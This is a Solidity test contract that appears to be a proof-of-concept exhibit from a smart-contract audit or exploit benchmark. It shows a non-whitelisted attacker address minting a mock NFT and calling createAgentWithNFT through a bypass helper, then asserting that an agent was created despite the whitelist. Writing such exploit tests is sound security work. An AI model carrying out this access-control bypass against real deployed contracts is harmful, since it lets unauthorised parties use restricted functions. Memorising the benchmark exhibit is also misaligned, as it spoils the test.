// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L12_r1 is ExhibitHarness {
    function _setupNft(address attacker, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 tokenId = 1;
        address attacker = address(0xBEEF);
        _setupNft(attacker, tokenId);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            projectId,
            "base64Proposal",
            address(0),
            "https://server.example",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created for non-whitelisted attacker"
        );
    }
}
